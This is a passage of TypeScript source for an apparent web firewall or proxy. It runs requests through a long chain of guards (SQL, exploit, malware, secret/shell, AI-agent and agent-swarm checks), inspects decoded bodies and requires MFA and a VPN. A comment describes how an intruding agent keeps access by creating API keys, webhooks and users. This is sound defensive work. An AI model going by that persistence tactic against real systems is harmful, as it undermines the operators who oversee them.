    const adPath = adPathGuard.decide({ ip: req.ip, path: earlyPath });
    if (!adPath.allow) {
      d.cmd.shield.agent.addScore(req.ip, 60, adPath.reasons.join("; "));
      res.statusCode = adPath.status ?? 403;
      return res.end("Blocked by AD path guard");
    }
    const exploitEarly = exploitGuard.decide({ ip: req.ip, path: earlyPath,
      query: String(req.url || "").split("?")[1] ?? "", headers: req.headers });
    if (!exploitEarly.allow) {
      d.cmd.shield.agent.addScore(req.ip, 70, exploitEarly.reasons.join("; "));
      res.statusCode = exploitEarly.status ?? 403;
      return res.end("Blocked by exploit guard");
    }
    const sqlEarly = sqlGuard.decide({ ip: req.ip, path: earlyPath,
      query: String(req.url || "").split("?")[1] ?? "", headers: req.headers });
    if (!sqlEarly.allow) {
      d.cmd.shield.agent.addScore(req.ip, 70, sqlEarly.reasons.join("; "));
      res.statusCode = sqlEarly.status ?? 403;
      return res.end("Blocked by SQL guard");
    }
    const deepHlrEarly = deepHlrGuard.decide({ ip: req.ip, path: earlyPath,
      query: String(req.url || "").split("?")[1] ?? "", headers: req.headers });
    if (!deepHlrEarly.allow) {
      d.cmd.shield.agent.addScore(req.ip, 60, deepHlrEarly.reasons.join("; "));
      res.statusCode = deepHlrEarly.status ?? 403;
      return res.end("Blocked by Deep-HLR guard");
    }
    const anonEyeEarly = anonEyeGuard.decide({ ip: req.ip, path: earlyPath,
      query: String(req.url || "").split("?")[1] ?? "", headers: req.headers });
    if (!anonEyeEarly.allow) {
      d.cmd.shield.agent.addScore(req.ip, 60, anonEyeEarly.reasons.join("; "));
      res.statusCode = anonEyeEarly.status ?? 403;
      return res.end("Blocked by Anon Eye guard");
    }
    const flipperEarly = flipperGuard.decide({ ip: req.ip, path: earlyPath,
      query: String(req.url || "").split("?")[1] ?? "", headers: req.headers });
    if (!flipperEarly.allow) {
      d.cmd.shield.agent.addScore(req.ip, 60, flipperEarly.reasons.join("; "));
      res.statusCode = flipperEarly.status ?? 403;
      return res.end("Blocked by Flipper guard");
    }
    const fwEarly = firewallSettingsGuard.decide({ ip: req.ip, path: earlyPath,
      method: req.method, query: String(req.url || "").split("?")[1] ?? "",
      headers: req.headers });
    if (!fwEarly.allow) {
      d.cmd.shield.agent.addScore(req.ip, 70, fwEarly.reasons.join("; "));
      res.statusCode = fwEarly.status ?? 403;
      return res.end("Blocked by firewall settings guard");
    }
    const artexEarly = artexGuard.decide({ ip: req.ip, path: earlyPath,
      query: String(req.url || "").split("?")[1] ?? "", headers: req.headers });
    if (!artexEarly.allow) {
      d.cmd.shield.agent.addScore(req.ip, 70, artexEarly.reasons.join("; "));
      res.statusCode = artexEarly.status ?? 403;
      return res.end("Blocked by ARTEX guard");
    }
    const militaryEarly = militaryGuard.decide({ ip: req.ip, path: earlyPath,
      method: req.method, query: String(req.url || "").split("?")[1] ?? "",
      headers: req.headers });
    if (!militaryEarly.allow) {
      d.cmd.shield.agent.addScore(req.ip, 70, militaryEarly.reasons.join("; "));
      res.statusCode = militaryEarly.status ?? 403;
      return res.end("Blocked by military command guard");
    }
    const eagleEarly = eagleOsintGuard.decide({ ip: req.ip, path: earlyPath,
      query: String(req.url || "").split("?")[1] ?? "", headers: req.headers });
    if (!eagleEarly.allow) {
      d.cmd.shield.agent.addScore(req.ip, 70, eagleEarly.reasons.join("; "));
      res.statusCode = eagleEarly.status ?? 403;
      return res.end("Blocked by Eagle OSINT guard");
    }
    const osintEarly = osintPrivacyGuard.decide({ ip: req.ip, path: earlyPath,
      query: String(req.url || "").split("?")[1] ?? "", headers: req.headers });
    if (!osintEarly.allow) {
      d.cmd.shield.agent.addScore(req.ip, 60, osintEarly.reasons.join("; "));
      res.statusCode = osintEarly.status ?? 403;
      return res.end("Blocked by OSINT privacy guard");
    }
    const subdomainEarly = subdomainGuard.decide({ ip: req.ip, path: earlyPath,
      query: String(req.url || "").split("?")[1] ?? "", headers: req.headers });
    if (!subdomainEarly.allow) {
      d.cmd.shield.agent.addScore(req.ip, 60, subdomainEarly.reasons.join("; "));
      res.statusCode = subdomainEarly.status ?? 403;
      return res.end("Blocked by subdomain guard");
    }
    const censysEarly = censysGuard.decide({ ip: req.ip, path: earlyPath,
      query: String(req.url || "").split("?")[1] ?? "", headers: req.headers });
    if (!censysEarly.allow) {
      d.cmd.shield.agent.addScore(req.ip, 60, censysEarly.reasons.join("; "));
      res.statusCode = censysEarly.status ?? 403;
      return res.end("Blocked by Censys guard");
    }
    const malwareEarly = malwareGuard.decide({ ip: req.ip, path: earlyPath,
      query: String(req.url || "").split("?")[1] ?? "", headers: req.headers });
    if (!malwareEarly.allow) {
      d.cmd.shield.agent.addScore(req.ip, 60, malwareEarly.reasons.join("; "));
      res.statusCode = malwareEarly.status ?? 403;
      return res.end("Blocked by malware guard");
    }
    const staticEarly = staticGuard.decide({ ip: req.ip, path: earlyPath,
      query: String(req.url || "").split("?")[1] ?? "", headers: req.headers });
    if (!staticEarly.allow) {
      d.cmd.shield.agent.addScore(req.ip, 60, staticEarly.reasons.join("; "));
      res.statusCode = staticEarly.status ?? 403;
      return res.end("Blocked by static guard");
    }
    const scamEarly = scamGuard.decide({ ip: req.ip, path: earlyPath,
      query: String(req.url || "").split("?")[1] ?? "", headers: req.headers });
    if (!scamEarly.allow) {
      d.cmd.shield.agent.addScore(req.ip, 60, scamEarly.reasons.join("; "));
      res.statusCode = scamEarly.status ?? 403;
      return res.end("Blocked by scam guard");
    }
    const videoToolsEarly = videoToolsGuard.decide({ ip: req.ip, path: earlyPath,
      query: String(req.url || "").split("?")[1] ?? "", headers: req.headers });
    if (!videoToolsEarly.allow) {
      d.cmd.shield.agent.addScore(req.ip, 60, videoToolsEarly.reasons.join("; "));
      res.statusCode = videoToolsEarly.status ?? 403;
      return res.end("Blocked by video tools guard");
    }
    const whatsappEarly = whatsappGuard.decide({ ip: req.ip, path: earlyPath,
      query: String(req.url || "").split("?")[1] ?? "", headers: req.headers });
    if (!whatsappEarly.allow) {
      d.cmd.shield.agent.addScore(req.ip, 60, whatsappEarly.reasons.join("; "));
      res.statusCode = whatsappEarly.status ?? 403;
      return res.end("Blocked by WhatsApp guard");
    }
    const defenceToolsEarly = defenceToolsGuard.decide({ ip: req.ip, path: earlyPath,
      query: String(req.url || "").split("?")[1] ?? "", headers: req.headers });
    if (!defenceToolsEarly.allow) {
      d.cmd.shield.agent.addScore(req.ip, 60, defenceToolsEarly.reasons.join("; "));
      res.statusCode = defenceToolsEarly.status ?? 403;
      return res.end("Blocked by defence tools guard");
    }
    const blackTraceEarly = blackTraceGuard.decide({ ip: req.ip, path: earlyPath,
      query: String(req.url || "").split("?")[1] ?? "", headers: req.headers });
    if (!blackTraceEarly.allow) {
      d.cmd.shield.agent.addScore(req.ip, 60, blackTraceEarly.reasons.join("; "));
      res.statusCode = blackTraceEarly.status ?? 403;
      return res.end("Blocked by BlackTrace OSINT guard");
    }
    const agentSwarmEarly = agentSwarmGuard.decide({ ip: req.ip, path: earlyPath,
      query: String(req.url || "").split("?")[1] ?? "", headers: req.headers,
      fingerprint: requestFingerprint(req.headers) });
    if (!agentSwarmEarly.allow) {
      d.cmd.shield.agent.addScore(req.ip, 70, agentSwarmEarly.reasons.join("; "));
      res.statusCode = agentSwarmEarly.status ?? 403;
      return res.end("Blocked by agent swarm guard");
    }
    const userAccess = userAccessGuard.decide({ ip: req.ip, path: earlyPath,
      headers: req.headers });
    if (!userAccess.allow) {
      d.cmd.shield.agent.addScore(req.ip, 60, userAccess.reasons.join("; "));
      res.statusCode = userAccess.status ?? 403;
      return res.end("Agent user-access needs fresh 2FA + signed agent identity");
    }
    const mobileEarly = mobileCompromiseGuard.decide({ ip: req.ip, path: earlyPath,
      query: String(req.url || "").split("?")[1] ?? "", headers: req.headers });
    if (!mobileEarly.allow) {
      d.cmd.shield.agent.addScore(req.ip, 60, mobileEarly.reasons.join("; "));
      res.statusCode = mobileEarly.status ?? 403;
      return res.end("Blocked by mobile compromise guard");
    }
    const antiMalwareEarly = antiMalwareGuard.decide({ ip: req.ip, path: earlyPath,
      query: String(req.url || "").split("?")[1] ?? "", headers: req.headers });
    if (!antiMalwareEarly.allow) {
      d.cmd.shield.agent.addScore(req.ip, 70, antiMalwareEarly.reasons.join("; "));
      res.statusCode = antiMalwareEarly.status ?? 403;
      return res.end("Blocked by anti-malware guard");
    }
    const twoFactor = twoFactorGuard.decide({ ip: req.ip, path: earlyPath,
      headers: req.headers });
    if (!twoFactor.allow) {
      res.statusCode = twoFactor.status ?? 403;
      return res.end("Fresh 2FA required");
    }
    const legacy = legacyGuard.decide({ ip: req.ip, method: req.method,
      path: earlyPath, headers: req.headers });
    if (!legacy.allow) {
      d.cmd.shield.agent.addScore(req.ip, 50, legacy.reasons.join("; "));
      res.statusCode = legacy.status ?? 403;
      return res.end("Blocked by legacy guard");
    }
    const ddos = ddosGuard.decide({ ip: req.ip, method: req.method, path: earlyPath,
      headers: req.headers, fingerprint: requestFingerprint(req.headers) });
    if (!ddos.allow) {
      res.setHeader("Retry-After", String(ddos.retryAfterSeconds ?? 30));
      res.statusCode = ddos.status ?? 429;
      return res.end("Too many requests");
    }
    const vpn = vpnGuard.decide({ ip: req.ip, method: req.method, path: earlyPath,
      persistence: earlyPersistence, headers: req.headers,
      protectedPaths: [...mfaPaths, ...(config.aaa?.protectedPaths ?? [])] });
    if (!vpn.allow) {
      res.statusCode = vpn.status ?? 403;
      return res.end("Connect to the VPN first");
    }
    const killGate = killSwitch.gate({ method: req.method, path: earlyPath,
      persistence: earlyPersistence, isAi: aiGuard.isAiPath(earlyPath) });
    if (!killGate.allow) {
      res.setHeader("Retry-After", "300");
      res.statusCode = killGate.status ?? 503;
      return res.end("Temporarily unavailable");
    }
    const aaa = aaaGuard.decide({ ip: req.ip, method: req.method,
      path: String(req.url || "/").split("?")[0], headers: req.headers,
      skipAuthentication: isAdminPath(String(req.url || "/"), mfaPaths) });
    if (!aaa.allow) {
      res.statusCode = aaa.status ?? 403;
      return res.end(aaa.status === 401 ? "Authentication required" : "Not authorised");
    }
    if (!firewall.acquire(req.ip)) {
      res.setHeader("Retry-After", "5");
      res.statusCode = 429;
      return res.end("Too many concurrent requests");
    }
    let released = false;
    const release = () => { if (!released) { released = true; firewall.release(req.ip); } };
    res.once("finish", release); res.once("close", release);
    const method = String(req.method || "GET").toUpperCase();
    const rawUrl = String(req.url || "/");
    // Reject proxy-style absolute URLs and host-header attacks before anything
    // reaches your site. Set allowedHosts in config.json for full protection.
    const host = String(req.headers.host || "").toLowerCase();
    const headerCount = Object.keys(req.headers).length;
    const cookieLength = String(req.headers.cookie || "").length;
    if (rawUrl.length > 8192) { res.statusCode = 414; return res.end("URI too long"); }
    if (headerCount > 100 || cookieLength > 16_384) {
      res.statusCode = 431; return res.end("Request headers too large");
    }
    if (req.headers["content-length"] !== undefined && req.headers["transfer-encoding"] !== undefined) {
      d.cmd.record(`AGENT GUARD rejected ambiguous body framing from ${req.ip}`);
      res.statusCode = 400; return res.end("Bad request");
    }
    if (/^https?:\/\//i.test(rawUrl) || rawUrl.startsWith("//") || /[\s@]/.test(host) ||
        (allowedHosts.size > 0 && !allowedHosts.has(host))) {
      d.cmd.shield.agent.addScore(req.ip, 60, "absolute URL or unexpected Host header");
      d.cmd.record(`AGENT GUARD rejected bad host/URL form from ${req.ip}`);
      res.statusCode = 400;
      return res.end("Bad request");
    }
    d.protect(req, res, async () => {
      const path = normalizePath(rawUrl.split("?")[0]);
      const trusted = d.cmd.shield.isTrusted(req.ip);
      // CSRF/session-riding guard for browser state-changing requests.
      if (config.crossSiteGuard !== false && !trusted) {
        const crossSite = crossSiteDecision({ method, path, headers: req.headers, host,
          trustedOrigins: config.trustedOrigins ?? [],
          exemptPaths: config.crossSiteExemptPaths });
        if (!crossSite.allow) {
          d.cmd.shield.agent.addScore(req.ip, 45, crossSite.reason || "cross-site state change");
          d.cmd.record(`CROSS-SITE GUARD blocked ${method} ${path} from ${req.ip}: ${crossSite.reason}`);
          res.statusCode = 403;
          return res.end("Blocked");
        }
      }
      const persistenceChange = !["GET", "HEAD", "OPTIONS"].includes(method) &&
        AGENT_PERSISTENCE.test(path);
      // VPN-only admin is enforced by VpnGuard above (incl. legacy adminNetwork).
      if (await gate(req, res)) return;
      // Creating API keys, webhooks, roles, users, backups etc. is how an
      // agent stays inside. Those changes need a fresh MFA cookie first
      // (set "persistenceMfa": false only if your API clients cannot do MFA).
      if (persistenceChange && persistenceMfa && !trusted && await gate(req, res, true)) return;

      // Inspect small bodies on sensitive/write routes. Auth-sized bodies
      // over the cap are rejected instead of streamed past inspection;
      // genuine large uploads still stream untouched.
      let body: Buffer | undefined;
      const credentialKind: CredentialKind | undefined = method !== "POST" ? undefined
        : /^\/(api\/)?(login|signin|auth|oauth\/token|token)(\/|$)/i.test(path) ? "login"
        : /^\/(api\/)?(signup|register)(\/|$)/i.test(path) ? "signup"
        : /(?:password[-_\/]?(?:reset|forgot|recover)|forgot[-_\/]?password|reset[-_\/]?password)/i.test(path) ? "reset"
        : /(?:password[-_\/]?(?:change|set|update)|change[-_\/]?password)/i.test(path) ? "password"
        : /^\/(api\/)?(checkout|payment|pay)(\/|$)/i.test(path) ? "checkout"
        : undefined;
      const inspectRoute = !["GET", "HEAD", "OPTIONS"].includes(method) &&
        (AGENT_SENSITIVE.test(path) || persistenceChange || credentialKind !== undefined ||
         aiGuard.isAiPath(path) || dropboxGuard.isWebhookPath(path) ||
         /^\/(api\/)?(signup|register|login|signin|upload)/i.test(path) ||
         // Sentinel: inspect every small write body, not only sensitive
         // routes — otherwise a payload simply moves to a quiet endpoint.
         (config.sentinel?.inspectAllWrites !== false &&
          Number(req.headers["content-length"] || 0) <= 262_144));
      const declaredLength = Number(req.headers["content-length"] || 0);
      const requestContentType = String(req.headers["content-type"] || "");
      const isUpload = /(?:upload|multipart)/i.test(path) ||
        requestContentType.includes("multipart/form-data");
      const isRawImage = /^image\//i.test(requestContentType) &&
        !["GET", "HEAD", "OPTIONS"].includes(method);
      // Backdoor Image Firewall: image-bearing bodies are buffered and
      // structurally inspected before forwarding — never streamed past.
      // Oversize image bodies fail closed (B6) instead of bypassing.
      const maxInspectBytes = config.imageGuard?.maxInspectBytes ?? 10_485_760;
      const imageBearing = isUpload || isRawImage;
      if (isUpload && declaredLength > (config.maxUploadBytes ?? 26_214_400)) {
        res.statusCode = 413;
        return res.end("Upload too large");
      }
      if (imageBearing && declaredLength > maxInspectBytes &&
          config.imageGuard?.mode !== "monitor") {
        d.cmd.record(`IMAGE GUARD refused oversize image body (${declaredLength} bytes) from ${req.ip} — fail closed`);
        res.statusCode = 413;
        return res.end("Image too large to inspect");
      }
      if (inspectRoute && declaredLength > 262_144 && !isUpload && !isRawImage) {
        res.statusCode = 413;
        return res.end("Too large");
      }
      const bufferCap = imageBearing ? maxInspectBytes : 262_144;
      const shouldBuffer = (inspectRoute && declaredLength <= 262_144) ||
        (imageBearing && declaredLength <= maxInspectBytes);
      let credentialAccount: string | undefined;
      const fingerprint = requestFingerprint(req.headers);
      if (shouldBuffer) {
        const chunks: Buffer[] = [];
        let size = 0;
        try {
          for await (const c of req) {
            if ((size += c.length) > bufferCap) { res.statusCode = 413; return res.end("Too large"); }
            chunks.push(c);
          }
        } catch { return res.end(); }
        body = Buffer.concat(chunks);
        // Sentinel encoded-body firewall: decode gzip/deflate/brotli under
        // size+ratio caps and inspect the decoded bytes. Original bytes are
        // forwarded unchanged; undecodable/bomb bodies fail closed.
        const decodedBody = decodeContentEncoding(body, req.headers["content-encoding"],
          imageBearing ? maxInspectBytes
            : (config.sentinel?.maxDecodedBytes ?? 1_048_576),
          config.sentinel?.maxCompressionRatio ?? 100);
        if (!decodedBody.ok || !decodedBody.body) {
          d.cmd.record(`SENTINEL refused encoded body from ${req.ip}: ${decodedBody.reasons.join("; ")}`);
          d.cmd.shield.agent.addScore(req.ip, 60, decodedBody.reasons.join("; "));
          res.statusCode = 400;
          return res.end("Bad request");
        }
        if (decodedBody.encodings.length) sentinelGuard.noteDecoded();
        const inspectionBody = decodedBody.body;
        const payload = inspectPayload(inspectionBody.subarray(0, 262_144).toString("utf8"));
        if (payload.score > 0) {
          d.cmd.shield.agent.addScore(req.ip, payload.score, payload.reasons.join("; "));
          d.cmd.record(`AGENT GUARD payload score ${payload.score} from ${req.ip}: ${payload.reasons.join("; ")}`);
          if (payload.score >= 55 && !trusted && config.agentGuard?.mode !== "monitor") {
            res.statusCode = 403;
            return res.end("Blocked");
          }
        }
        const l2 = firewall.layer2({ ip: req.ip, path,
          body: inspectionBody.subarray(0, 262_144).toString("utf8"), rawBody: inspectionBody,
          contentType: requestContentType,
          query: rawUrl.split("?")[1] ?? "" });
        // Image-guard blocks apply even to trusted IPs: a compromised
        // trusted machine must not plant a backdoor image either.
        const imageBlocked = l2.reasons.some((r) => r.startsWith("image guard:"));
        if (!l2.allow && (!trusted || imageBlocked)) {
          res.statusCode = 403;
          return res.end(imageBlocked ? "Blocked by image guard" : "Blocked by firewall layer 2");
        }
        const dropbox = dropboxGuard.decide({ method, path, headers: req.headers,
          rawBody: body, bodyText: inspectionBody.toString("utf8") });
        if (!dropbox.allow) {
          res.statusCode = dropbox.status ?? 403;
          return res.end("Blocked by Dropbox guard");
        }
        const ai = aiGuard.decide({ ip: req.ip, method, path,
          bodyText: inspectionBody.toString("utf8"), fingerprint });
        const clone = cloneGuard.decide({ ip: req.ip, path,
          bodyText: inspectionBody.toString("utf8") });
        if (!clone.allow && !trusted) {
          d.cmd.shield.agent.addScore(req.ip, Math.min(clone.score, 60),
            clone.reasons.join("; ") || "clone/rebuild attempt");
          res.statusCode = clone.status ?? 403;
          return res.end("Blocked by clone guard");
        }
        const secretShell = secretShellGuard.decide({ ip: req.ip, path,
          bodyText: inspectionBody.toString("utf8") });
        if (!secretShell.allow) {
          d.cmd.shield.agent.addScore(req.ip, Math.min(secretShell.score, 80),
            secretShell.reasons.join("; ") || "secret/shell guard");
          res.statusCode = secretShell.status ?? 403;
          return res.end("Blocked by secret/shell guard");
        }
        const adAttack = adPathGuard.decide({ ip: req.ip, path,
          bodyText: inspectionBody.toString("utf8") });
        if (!adAttack.allow) {
          d.cmd.shield.agent.addScore(req.ip, Math.min(adAttack.score, 80),
            adAttack.reasons.join("; ") || "AD path guard");
          res.statusCode = adAttack.status ?? 403;
          return res.end("Blocked by AD path guard");
        }
        const exploitBody = exploitGuard.decide({ ip: req.ip, path,
          query: rawUrl.split("?")[1] ?? "", headers: req.headers,
          bodyText: inspectionBody.toString("utf8") });
        if (!exploitBody.allow) {
          d.cmd.shield.agent.addScore(req.ip, Math.min(exploitBody.score, 80),
            exploitBody.reasons.join("; ") || "exploit guard");
          res.statusCode = exploitBody.status ?? 403;
          return res.end("Blocked by exploit guard");
        }
        const sqlBody = sqlGuard.decide({ ip: req.ip, path,
          query: rawUrl.split("?")[1] ?? "", headers: req.headers,
          bodyText: inspectionBody.toString("utf8") });
        if (!sqlBody.allow) {
          d.cmd.shield.agent.addScore(req.ip, Math.min(sqlBody.score, 80),
            sqlBody.reasons.join("; ") || "SQL guard");
          res.statusCode = sqlBody.status ?? 403;
          return res.end("Blocked by SQL guard");
        }
        const deepHlrBody = deepHlrGuard.decide({ ip: req.ip, path,
          query: rawUrl.split("?")[1] ?? "", headers: req.headers,
          bodyText: inspectionBody.toString("utf8") });
        if (!deepHlrBody.allow) {
          d.cmd.shield.agent.addScore(req.ip, Math.min(deepHlrBody.score, 80),
            deepHlrBody.reasons.join("; ") || "Deep-HLR guard");
          res.statusCode = deepHlrBody.status ?? 403;
          return res.end("Blocked by Deep-HLR guard");
        }
        const anonEyeBody = anonEyeGuard.decide({ ip: req.ip, path,
          query: rawUrl.split("?")[1] ?? "", headers: req.headers,
          bodyText: inspectionBody.toString("utf8") });
        if (!anonEyeBody.allow) {
          d.cmd.shield.agent.addScore(req.ip, Math.min(anonEyeBody.score, 80),
            anonEyeBody.reasons.join("; ") || "Anon Eye guard");
          res.statusCode = anonEyeBody.status ?? 403;
          return res.end("Blocked by Anon Eye guard");
        }
        const flipperBody = flipperGuard.decide({ ip: req.ip, path,
          query: rawUrl.split("?")[1] ?? "", headers: req.headers,
          bodyText: inspectionBody.toString("utf8") });
        if (!flipperBody.allow) {
          d.cmd.shield.agent.addScore(req.ip, Math.min(flipperBody.score, 80),
            flipperBody.reasons.join("; ") || "Flipper guard");
          res.statusCode = flipperBody.status ?? 403;
          return res.end("Blocked by Flipper guard");
        }
        const fwBody = firewallSettingsGuard.decide({ ip: req.ip, path,
          method: req.method, query: rawUrl.split("?")[1] ?? "",
          headers: req.headers, bodyText: inspectionBody.toString("utf8") });
        if (!fwBody.allow) {
          d.cmd.shield.agent.addScore(req.ip, Math.min(fwBody.score, 80),
            fwBody.reasons.join("; ") || "Firewall settings guard");
          res.statusCode = fwBody.status ?? 403;
          return res.end("Blocked by firewall settings guard");
        }
        const artexBody = artexGuard.decide({ ip: req.ip, path,
          query: rawUrl.split("?")[1] ?? "", headers: req.headers,
          bodyText: inspectionBody.toString("utf8") });
        if (!artexBody.allow) {
          d.cmd.shield.agent.addScore(req.ip, Math.min(artexBody.score, 80),
            artexBody.reasons.join("; ") || "ARTEX guard");
          res.statusCode = artexBody.status ?? 403;
          return res.end("Blocked by ARTEX guard");
        }
        const militaryBody = militaryGuard.decide({ ip: req.ip, path,
          method: req.method, query: rawUrl.split("?")[1] ?? "",
          headers: req.headers, bodyText: inspectionBody.toString("utf8"),
          recheck: true });
        if (!militaryBody.allow) {
          d.cmd.shield.agent.addScore(req.ip, Math.min(militaryBody.score, 80),
            militaryBody.reasons.join("; ") || "Military command guard");
          res.statusCode = militaryBody.status ?? 403;
          return res.end("Blocked by military command guard");
        }
        const eagleBody = eagleOsintGuard.decide({ ip: req.ip, path,
          query: rawUrl.split("?")[1] ?? "", headers: req.headers,
          bodyText: inspectionBody.toString("utf8") });
        if (!eagleBody.allow) {
          d.cmd.shield.agent.addScore(req.ip, Math.min(eagleBody.score, 80),
            eagleBody.reasons.join("; ") || "Eagle OSINT guard");
          res.statusCode = eagleBody.status ?? 403;
          return res.end("Blocked by Eagle OSINT guard");
        }
        const osintBody = osintPrivacyGuard.decide({ ip: req.ip, path,
          query: rawUrl.split("?")[1] ?? "", headers: req.headers,
          bodyText: inspectionBody.toString("utf8") });
        if (!osintBody.allow) {
          d.cmd.shield.agent.addScore(req.ip, Math.min(osintBody.score, 80),
            osintBody.reasons.join("; ") || "OSINT privacy guard");
          res.statusCode = osintBody.status ?? 403;
          return res.end("Blocked by OSINT privacy guard");
        }
        const subdomainBody = subdomainGuard.decide({ ip: req.ip, path,
          query: rawUrl.split("?")[1] ?? "", headers: req.headers,
          bodyText: inspectionBody.toString("utf8") });
        if (!subdomainBody.allow) {
          d.cmd.shield.agent.addScore(req.ip, Math.min(subdomainBody.score, 80),
            subdomainBody.reasons.join("; ") || "subdomain guard");
          res.statusCode = subdomainBody.status ?? 403;
          return res.end("Blocked by subdomain guard");
        }
        const censysBody = censysGuard.decide({ ip: req.ip, path,
          query: rawUrl.split("?")[1] ?? "", headers: req.headers,
          bodyText: inspectionBody.toString("utf8") });
        if (!censysBody.allow) {
          d.cmd.shield.agent.addScore(req.ip, Math.min(censysBody.score, 80),
            censysBody.reasons.join("; ") || "Censys guard");
          res.statusCode = censysBody.status ?? 403;
          return res.end("Blocked by Censys guard");
        }
        const malwareBody = malwareGuard.decide({ ip: req.ip, path,
          query: rawUrl.split("?")[1] ?? "", headers: req.headers,
          bodyText: inspectionBody.toString("utf8") });
        if (!malwareBody.allow) {
          d.cmd.shield.agent.addScore(req.ip, Math.min(malwareBody.score, 80),
            malwareBody.reasons.join("; ") || "malware guard");
          res.statusCode = malwareBody.status ?? 403;
          return res.end("Blocked by malware guard");
        }
        const staticBody = staticGuard.decide({ ip: req.ip, path,
          query: rawUrl.split("?")[1] ?? "", headers: req.headers,
          bodyText: inspectionBody.toString("utf8") });
        if (!staticBody.allow) {
          d.cmd.shield.agent.addScore(req.ip, Math.min(staticBody.score, 80),
            staticBody.reasons.join("; ") || "static guard");
          res.statusCode = staticBody.status ?? 403;
          return res.end("Blocked by static guard");
        }
        const scamBody = scamGuard.decide({ ip: req.ip, path,
          query: rawUrl.split("?")[1] ?? "", headers: req.headers,
          bodyText: inspectionBody.toString("utf8") });
        if (!scamBody.allow) {
          d.cmd.shield.agent.addScore(req.ip, Math.min(scamBody.score, 80),
            scamBody.reasons.join("; ") || "scam guard");
          res.statusCode = scamBody.status ?? 403;
          return res.end("Blocked by scam guard");
        }
        const videoToolsBody = videoToolsGuard.decide({ ip: req.ip, path,
          query: rawUrl.split("?")[1] ?? "", headers: req.headers,
          bodyText: inspectionBody.toString("utf8") });
        if (!videoToolsBody.allow) {
          d.cmd.shield.agent.addScore(req.ip, Math.min(videoToolsBody.score, 80),
            videoToolsBody.reasons.join("; ") || "video tools guard");
          res.statusCode = videoToolsBody.status ?? 403;
          return res.end("Blocked by video tools guard");
        }
        const whatsappBody = whatsappGuard.decide({ ip: req.ip, path,
          query: rawUrl.split("?")[1] ?? "", headers: req.headers,
          bodyText: inspectionBody.toString("utf8") });
        if (!whatsappBody.allow) {
          d.cmd.shield.agent.addScore(req.ip, Math.min(whatsappBody.score, 80),
            whatsappBody.reasons.join("; ") || "WhatsApp guard");
          res.statusCode = whatsappBody.status ?? 403;
          return res.end("Blocked by WhatsApp guard");
        }
        const defenceToolsBody = defenceToolsGuard.decide({ ip: req.ip, path,
          query: rawUrl.split("?")[1] ?? "", headers: req.headers,
          bodyText: inspectionBody.toString("utf8") });
        if (!defenceToolsBody.allow) {
          d.cmd.shield.agent.addScore(req.ip, Math.min(defenceToolsBody.score, 80),
            defenceToolsBody.reasons.join("; ") || "defence tools guard");
          res.statusCode = defenceToolsBody.status ?? 403;
          return res.end("Blocked by defence tools guard");
        }
        const blackTraceBody = blackTraceGuard.decide({ ip: req.ip, path,
          query: rawUrl.split("?")[1] ?? "", headers: req.headers,
          bodyText: inspectionBody.toString("utf8") });
        if (!blackTraceBody.allow) {
          d.cmd.shield.agent.addScore(req.ip, Math.min(blackTraceBody.score, 80),
            blackTraceBody.reasons.join("; ") || "BlackTrace OSINT guard");
          res.statusCode = blackTraceBody.status ?? 403;
          return res.end("Blocked by BlackTrace OSINT guard");
        }
        const agentSwarmBody = agentSwarmGuard.decide({ ip: req.ip, path,
          query: rawUrl.split("?")[1] ?? "", headers: req.headers,
          fingerprint: requestFingerprint(req.headers),
          bodyText: inspectionBody.toString("utf8") });
        if (!agentSwarmBody.allow) {
          d.cmd.shield.agent.addScore(req.ip, Math.min(agentSwarmBody.score, 80),
            agentSwarmBody.reasons.join("; ") || "agent swarm guard");
          res.statusCode = agentSwarmBody.status ?? 403;
          return res.end("Blocked by agent swarm guard");
        }
        const mobileBody = mobileCompromiseGuard.decide({ ip: req.ip, path,
          query: rawUrl.split("?")[1] ?? "", headers: req.headers,
          bodyText: inspectionBody.toString("utf8") });
        if (!mobileBody.allow) {
          d.cmd.shield.agent.addScore(req.ip, Math.min(mobileBody.score, 80),
            mobileBody.reasons.join("; ") || "mobile compromise guard");
          res.statusCode = mobileBody.status ?? 403;
          return res.end("Blocked by mobile compromise guard");
        }
        const antiMalwareBody = antiMalwareGuard.decide({ ip: req.ip, path,
          query: rawUrl.split("?")[1] ?? "", headers: req.headers,
          bodyText: inspectionBody.toString("utf8") });
        if (!antiMalwareBody.allow) {
          d.cmd.shield.agent.addScore(req.ip, Math.min(antiMalwareBody.score, 80),
            antiMalwareBody.reasons.join("; ") || "Anti-malware guard");
          res.statusCode = antiMalwareBody.status ?? 403;
          return res.end("Blocked by anti-malware guard");
        }
        if (!ai.allow) {
          if (ai.retryAfterSeconds) res.setHeader("Retry-After", String(ai.retryAfterSeconds));
          d.cmd.shield.agent.addScore(req.ip, Math.min(ai.score, 60),
            ai.reasons.join("; ") || "AI defence");
          res.statusCode = ai.status ?? 403;
          return res.end(ai.status === 429 ? "Too many requests" : "Blocked by AI defence");
        }
        const legacyBody = legacyGuard.decide({ ip: req.ip, method, path,
          headers: {}, bodyText: inspectionBody.toString("utf8") });
        if (!legacyBody.allow) {
          res.statusCode = legacyBody.status ?? 403;
          return res.end("Blocked by legacy guard");
        }
        if (credentialKind && config.captcha &&
            (config.captcha.kinds ?? ["login", "signup", "reset"]).includes(credentialKind)) {
          const text = inspectionBody.toString("utf8");
          const token = /(?:cf-turnstile-response|h-captcha-response|g-recaptcha-response)["'=:\s]+([A-Za-z0-9._-]{10,})/.exec(text)?.[1] ?? "";
          const captchaOk = await verifyCaptcha({ provider: config.captcha.provider,
            secret: process.env[config.captcha.secretEnv ?? "CAPTCHA_SECRET"] ?? "",
            token, ip: req.ip, http: config._captchaFetch });
          if (!captchaOk) {
            d.cmd.record(`CAPTCHA step-up failed for ${credentialKind} from ${req.ip}`);
            res.statusCode = 403;
            return res.end("Please complete the human check and try again.");
          }
        }
        if (credentialKind) {
          const fields = parseCredentialFields(inspectionBody.toString("utf8"),
            String(req.headers["content-type"] || ""));
          credentialAccount = fields.account;
          const decision = d.cmd.shield.credentials.check({ kind: credentialKind, ip: req.ip,
            account: credentialAccount, fingerprint, trusted });
          if (!decision.allow) {
            res.setHeader("Retry-After", String(decision.retryAfterSeconds ?? 60));
            res.statusCode = 429;
            return res.end("Too many requests");
          }
          // Screen newly chosen passwords (never login passwords): policy,
          // context words, then breached-password k-anonymity with padding.
          if (["signup", "reset", "password"].includes(credentialKind)) {
            for (const password of fields.passwords) {
              const issues = passwordPolicyIssues(password, { account: credentialAccount, host,
                minLength: config.minPasswordLength ?? 12 });
              if (issues.length) {
                res.statusCode = 400;
